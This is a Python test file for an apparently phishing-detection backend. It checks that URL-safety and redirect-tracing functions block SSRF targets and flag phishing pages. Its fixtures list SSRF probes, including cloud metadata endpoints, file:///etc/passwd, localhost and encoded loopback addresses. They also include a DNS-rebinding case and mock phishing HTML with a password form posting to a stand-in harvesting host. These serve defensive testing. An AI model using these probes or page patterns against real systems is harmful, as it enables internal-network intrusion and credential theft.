import socket
from unittest.mock import MagicMock
import pytest

from backend import detector


@pytest.mark.parametrize("bad_url", [
    "",
    None,
    "ftp://example.com/file",
    "file:///etc/passwd",
    "javascript:alert(1)",
    "http://localhost/admin",
    "http://localhost:8000/",
    "http://sub.localhost/test",
    "http://printer.local/status",
    "http://127.0.0.1/",
    "http://127.0.0.1:8080/api",
    "http://[::1]/",
    "http://10.0.0.1/",
    "http://172.16.0.1/",
    "http://192.168.1.1/",
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://service.internal/secret",
    "http://0.0.0.0/",
    "http://2130706433/",
    "http://0x7f000001/",
])
def test_is_safe_url_blocks_ssrf_targets(bad_url):
    assert detector.is_safe_url(bad_url) is False


def test_is_safe_url_allows_public_domain(monkeypatch):
    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))],
    )
    assert detector.is_safe_url("https://example.com/login") is True


def test_is_safe_url_blocks_dns_resolving_to_private_ip(monkeypatch):
    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.5", 0))],
    )
    assert detector.is_safe_url("https://rebind.attacker.com/") is False


def test_trace_redirects_http_chain(monkeypatch):
    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))],
    )

    resp1 = MagicMock(status_code=302, headers={"Location": "https://step2.example.com/next"})
    resp2 = MagicMock(status_code=200, headers={}, text="<html><body>Safe page</body></html>")
    calls = iter([resp1, resp2])
    monkeypatch.setattr(detector.requests, "get", lambda *a, **kw: next(calls))

    final_url, chain, penalty, extra = detector.trace_redirects("http://step1.example.com")
    assert final_url == "https://step2.example.com/next"
    assert len(chain) == 2
    assert penalty == pytest.approx(0.1)
    assert extra == {}


def test_trace_redirects_blocks_ssrf_redirect(monkeypatch):
    def fake_getaddrinfo(host, port):
        if "169.254.169.254" in host or "localhost" in host:
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 0))]
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))]

    monkeypatch.setattr(socket, "getaddrinfo", fake_getaddrinfo)
    resp1 = MagicMock(status_code=302, headers={"Location": "http://169.254.169.254/latest/meta-data/"})
    monkeypatch.setattr(detector.requests, "get", lambda *a, **kw: resp1)

    _, chain, penalty, _ = detector.trace_redirects("https://evil.example.com")
    assert penalty == 1.0
    assert any("Blocked" in item for item in chain)


def test_trace_redirects_js_and_aitm_detection(monkeypatch):
    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))],
    )

    resp1 = MagicMock(
        status_code=200,
        headers={},
        text="<script>window.location='https://phish.example.com/auth'</script>",
    )
    resp2 = MagicMock(
        status_code=200,
        headers={},
        text=(
            "<html><!-- evilginx phishlet -->"
            "<iframe style='width:100%;height:100vh;position:fixed'></iframe>"
            "<form action='https://harvest.evil.com/post'><input type='password'></form>"
            "</html>"
        ),
    )
    calls = iter([resp1, resp2])
    monkeypatch.setattr(detector.requests, "get", lambda *a, **kw: next(calls))

    final_url, chain, penalty, extra = detector.trace_redirects("https://start.example.com")
    assert final_url == "https://phish.example.com/auth"
    assert "known_phishing_kit" in extra
    assert "aitm_browser_in_browser" in extra
    assert "credential_harvesting_mismatch" in extra
    assert penalty == 1.0
